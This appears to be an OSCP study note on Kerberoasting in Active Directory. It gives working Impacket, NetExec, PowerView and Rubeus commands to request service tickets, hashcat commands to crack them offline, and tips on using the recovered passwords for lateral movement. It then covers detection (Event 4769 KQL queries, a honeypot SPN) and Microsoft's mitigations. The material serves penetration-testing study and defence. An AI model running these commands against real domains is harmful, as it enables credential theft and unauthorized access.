---
title: Kerberoasting (kerberoastable service accounts)
description: Any domain user can request a service ticket for an account with an SPN,
  then crack the RC4-encrypted hash offline to recover the service account's cleartext
  password. Covers how it is done, the MITRE ATT&CK mapping (T1558.003), and the
  Microsoft-documented fixes — gMSA/dMSA, AES, and event 4769 detection.
tags:
  - oscp
  - techniques
  - windows
  - active-directory
  - kerberos
  - kerberoasting
  - credential-access
  - mitre
---

# Kerberoasting (kerberoastable service accounts)

[[OSCP/05-Windows-Escalation/Kerberos TGT|Kerberos TGT acquisition]] · [[OSCP/06-Active-Directory/03-Kerberos-Certificates-and-Delegation#Kerberoasting (step 4 — crackable user service accounts)\|AD Kerberos workflow]] · [[OSCP/Reference/Active-Directory#Kerberoasting\|AD reference]] · [[OSCP/05-Windows-Escalation/README\|Phase guide]]

> [!note] When to use
> Any **authenticated domain user** (no admin rights) can ask the KDC for a service ticket (**TGS**) for any account that has a **Service Principal Name (SPN)**. Part of that ticket is encrypted with the **service account's password hash**, so you crack it **offline** — no traffic to the target, no lockout risk. Pays off when a service runs under a **user account** (not a machine account) with a **weak password**, because those hashes are the ones that crack. The reward is often a privileged credential.

---

## How it is done

The flow is: **find SPNs → request TGS → crack offline → authenticate as the service account.**

### 1. Find kerberoastable accounts

Only **user** accounts with an SPN are worth it — machine-account passwords are 120-char random and will not crack.

```bash
# From Linux (Impacket) — lists SPNs for user accounts
impacket-GetUserSPNs <DOMAIN>/<USERNAME>:'<PASSWORD>' -dc-ip <DC_IP>

# From Linux (NetExec)
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --kerberoasting hashes.kerberoasting
```

```powershell
# From Windows (PowerView) — enumerate user SPNs in the domain
Get-DomainUser -SPN | Select-Object samaccountname,serviceprincipalname
```

**Raw LDAP filter** (what every tool above runs underneath) — user accounts with an SPN, excluding `krbtgt`:

```text
(&(samAccountType=805306368)(servicePrincipalName=*)(!(cn=krbtgt)))
```

**Triage for crackability** — not every SPN account is a good target. Rank them:

```powershell
# High value: privileged SPN accounts (adminCount=1 → in or formerly in a protected group)
Get-DomainUser -SPN -AdminCount | Select samaccountname,serviceprincipalname,memberof

# Crackability: accounts that still allow RC4 (blank or RC4-inclusive enc types) crack fastest
Get-DomainUser -SPN | Select samaccountname,'msds-supportedencryptiontypes',pwdlastset
```

Prefer accounts that are **privileged**, allow **RC4**, and have an **old `pwdLastSet`** (a long-lived, likely human-chosen password). Rubeus summarizes this for you:

```powershell
.\Rubeus.exe kerberoast /stats   # counts of kerberoastable accounts by supported encryption type
```

> [!caution] Watch for honeypot SPNs
> Defenders plant **decoy service accounts** (strong password, never used, [Event 4769](https://learn.microsoft.com/windows/security/threat-protection/auditing/event-4769) wired to alert on any ticket request). An SPN account that is disabled, has `pwdLastSet` far in the past yet a very recent `whenCreated`, or a name that is too inviting (`svc_backup_admin`) may be bait. Roasting it can raise the first alarm — see the detection section.

### 2. Request the service tickets (the roast)

```bash
# Impacket — request and dump crackable hashes
impacket-GetUserSPNs <DOMAIN>/<USERNAME>:'<PASSWORD>' -dc-ip <DC_IP> -request -outputfile hashes.kerberoast

# With Kerberos auth + clock-skew offset (no NTLM)
faketime 'now + 8 hours' impacket-GetUserSPNs -dc-ip <DC_IP> -request <DOMAIN>/<USERNAME>:'<PASSWORD>' -k -dc-host <DC_FQDN>
```

```powershell
# Rubeus from Windows — writes hashes to a file
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast

# Rubeus — target only RC4-crackable, AES-weak accounts (opsec: /rc4opsec)
.\Rubeus.exe kerberoast /rc4opsec /outfile:hashes.kerberoast
```

> [!warning] RC4 is what makes it crackable
> The attack is only practical because the ticket portion is encrypted with **RC4 (etype 23, hashcat `$krb5tgs$23$`)**, derived straight from the account's NT hash. If the account only supports **AES (etype 17/18)**, the hash is far harder to crack — attackers often **force RC4 downgrade** by requesting an RC4 ticket when the account still allows it. See the fix section below.

### 3. Crack offline

```bash
# RC4 tickets  → hashcat mode 13100
hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# AES128 → -m 19600 ; AES256 → -m 19700 (much slower, often infeasible)
```

### 4. Use the recovered password

A cracked service-account password is a **cleartext domain credential** — pivot straight into [[OSCP/05-Windows-Escalation/Kerberos TGT|a TGT]], Evil-WinRM, or lateral movement. Service accounts are frequently over-privileged, so check group membership first.

---

## MITRE ATT&CK mapping

| Field | Value |
|-------|-------|
| **Technique** | [T1558.003 — Steal or Forge Kerberos Tickets: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/) |
| **Parent technique** | [T1558 — Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/) |
| **Tactic** | [Credential Access (TA0006)](https://attack.mitre.org/tactics/TA0006/) |
| **Listed mitigation** | [M1041 — Encrypt Sensitive Information](https://attack.mitre.org/mitigations/M1041/) (use AES; strong keys) |
| **Key data source** | Windows Security **Event 4769** (Kerberos service ticket requested), especially with RC4 |

> [!info] What ATT&CK says
> T1558.003 is **Credential Access**, not execution — it needs **prior domain access** (a valid account), so defenders have many chances to catch it before it leads to privilege escalation or lateral movement. MITRE notes tickets "may be encrypted with the RC4 algorithm," which is exactly the weakness the crack exploits. Control mappings (CTID) tie it to least privilege (**AC-06**), account management (**AC-02**), and authenticator management (**IA-05**).

---

## Detecting kerberoastable accounts

Two sides of the same coin: **audit your own exposure** (find the roastable surface before an attacker does) and **detect the attack in progress**.

### Audit the exposure (find roastable accounts)

```powershell
# Built-in ActiveDirectory module — every user SPN that still permits RC4
Get-ADUser -Filter {ServicePrincipalName -like "*"} -Properties ServicePrincipalName,msDS-SupportedEncryptionTypes,adminCount,PasswordLastSet |
  Where-Object { $_.'msDS-SupportedEncryptionTypes' -eq $null -or ($_.'msDS-SupportedEncryptionTypes' -band 0x4) } |
  Select-Object SamAccountName,adminCount,PasswordLastSet,msDS-SupportedEncryptionTypes
```

- **BloodHound** marks user nodes with an SPN; the pre-built *"Kerberoastable accounts"* query lists them, and paths from them show the blast radius.
- **PingCastle / Purple Knight** flag kerberoastable and RC4-only service accounts in their AD risk reports.
- **Microsoft Defender for Identity** raises the identity posture assessment for weak/legacy encryption and over-privileged service accounts.

The riskiest rows: `adminCount=1`, blank or RC4-inclusive `msDS-SupportedEncryptionTypes`, and a stale `PasswordLastSet` (long-lived, human-set password).

### Detect the attack (Event 4769)

The KDC logs **Event ID 4769** on every service-ticket request. The tells are **RC4 (`0x17`)** ticket encryption, one account requesting **many distinct SPNs** in a short window, and requests for **high-value or decoy** SPNs. Baseline: legitimate clients overwhelmingly request **AES (`0x12`)**, so a burst of `0x17` stands out.

- [4769(S, F): A Kerberos service ticket was requested](https://learn.microsoft.com/windows/security/threat-protection/auditing/event-4769) — the authoritative field reference.
- Enable it via **Audit Kerberos Service Ticket Operations** (Advanced Audit Policy → Account Logon).

**Microsoft Sentinel / Log Analytics (KQL)** — RC4 tickets requested by real users (exclude machine `$` accounts, exclude `krbtgt`):

```kusto
SecurityEvent
| where EventID == 4769
| where TicketEncryptionType == "0x17"            // RC4
| where ServiceName !endswith "$" and ServiceName != "krbtgt"
| where AccountName !endswith "$"
| summarize RequestCount = count(), SPNs = make_set(ServiceName) by AccountName, bin(TimeGenerated, 1h)
| where RequestCount > 10                          // tune to your baseline
```

> [!tip] Honeypot (canary) service account — the highest-signal detector
> Create a decoy user with an SPN, a 25+ char password, deny-interactive-logon, and **no real use**. Any [Event 4769](https://learn.microsoft.com/windows/security/threat-protection/auditing/event-4769) naming that SPN is almost certainly an attacker, because nothing legitimate ever requests its ticket — near-zero false positives.
> ```powershell
> New-ADUser -Name "svc-sql-reports" -ServicePrincipalNames "MSSQLSvc/decoy.corp.local:1433" `
>   -AccountPassword (Read-Host -AsSecureString) -Enabled $true
> # then alert on any 4769 where ServiceName == "svc-sql-reports"
> ```
> Caveat: once AES is available, the 4769 encryption field may read AES (`0x12`) even if the account still allows RC4 — so alert on the **SPN name itself**, not just the encryption type, for the decoy.

### Defender for Identity alert

Microsoft Defender for Identity ships a built-in **"Suspected Kerberos SPN exposure (Kerberoasting)"** alert that correlates the 4769 behavior above without custom rules — the fastest path to detection if you already run MDI.

---

## How to fix it (Microsoft documentation)

Microsoft's dedicated guidance ranks the controls below — the first two remove the attack's value, the rest shrink the window and add detection. See [Microsoft's guidance to help mitigate Kerberoasting](https://www.microsoft.com/security/blog/2024/10/11/microsofts-guidance-to-help-mitigate-kerberoasting/).

### 1. Replace user service accounts with managed accounts

Microsoft's **top recommendation**: use **Group Managed Service Accounts (gMSA)** or **Delegated Managed Service Accounts (dMSA)** wherever possible. Their passwords are **120+ random characters, auto-rotated** by AD, so even an RC4 hash is uncrackable.

- [Group Managed Service Accounts overview](https://learn.microsoft.com/windows-server/security/group-managed-service-accounts/group-managed-service-accounts-overview)

### 2. Enforce AES and stop RC4 downgrade

Configure all service accounts to use **AES (128/256-bit)** for Kerberos ticket encryption. Set the account's `msDS-SupportedEncryptionTypes` explicitly.

> [!danger] A blank value defaults to RC4
> Per [KB5021131](https://support.microsoft.com/en-us/help/5021131), gMSA and other AD accounts **do not get `msDS-SupportedEncryptionTypes` set automatically**, and when the attribute is blank the KDC **falls back to RC4** — so you must set it yourself.

```powershell
# Force AES-only (0x18 = AES128 0x08 + AES256 0x10) on a service account
Set-ADUser -Identity <svc_account> -Replace @{"msDS-SupportedEncryptionTypes"=24}
# then reset the password so an AES key is generated
```

- [Detect and remediate RC4 in Kerberos](https://learn.microsoft.com/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [Decrypting the selection of supported Kerberos encryption types](https://techcommunity.microsoft.com/blog/coreinfrastructureandsecurityblog/decrypting-the-selection-of-supported-kerberos-encryption-types/1628797)
- [Beyond RC4 for Windows authentication](https://www.microsoft.com/windows-server/blog/2025/12/03/beyond-rc4-for-windows-authentication/) — Microsoft's RC4 deprecation timeline (verify current dates)

### 3. Strong passwords + least privilege

Where a user service account is unavoidable, give it a **long (25+ character) complex password** so offline cracking fails, and keep it **out of privileged groups** (least privilege, AC-06). Remove **unused SPNs**.

### 4. Detect it

Monitoring is the backstop when prevention lags — **Event 4769 (RC4 bursts)**, a **honeypot SPN**, and **Defender for Identity**. See the full [[#Detect the attack (Event 4769)\|detection section above]] for queries and the canary-account recipe.

> [!tip] Reading the ticket type caveat
> When AES is available, the 4769 ticket field shows AES (`0x12`/`0x11`) **even if RC4 is still permitted** by the account — so the ticket field alone does not prove RC4 is disabled. Confirm via `msDS-SupportedEncryptionTypes` on the account.

---

## Proof

Record the **SPN/account** you roasted, the **hashcat mode and cracked password**, and the **authenticated action** it unlocked (`whoami`, group membership, a shell). Note whether the account was over-privileged — that is the finding, not the hash itself. Delete captured hashes on cleanup.

## See also

- [[OSCP/06-Active-Directory/01-AD-Enumeration#Kerberoasting\|AD enumeration — finding SPNs]]
- [[OSCP/06-Active-Directory/03-Kerberos-Certificates-and-Delegation#Kerberoasting (step 4 — crackable user service accounts)\|AD Kerberos attack chain]]
- [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes\|Kerberos study notes]]
- [[OSCP/Reference/Active-Directory#Kerberoasting\|AD reference — one-liners]]
- [[OSCP/05-Windows-Escalation/Kerberos TGT|Kerberos TGT acquisition]] — turn the cracked credential into a ticket
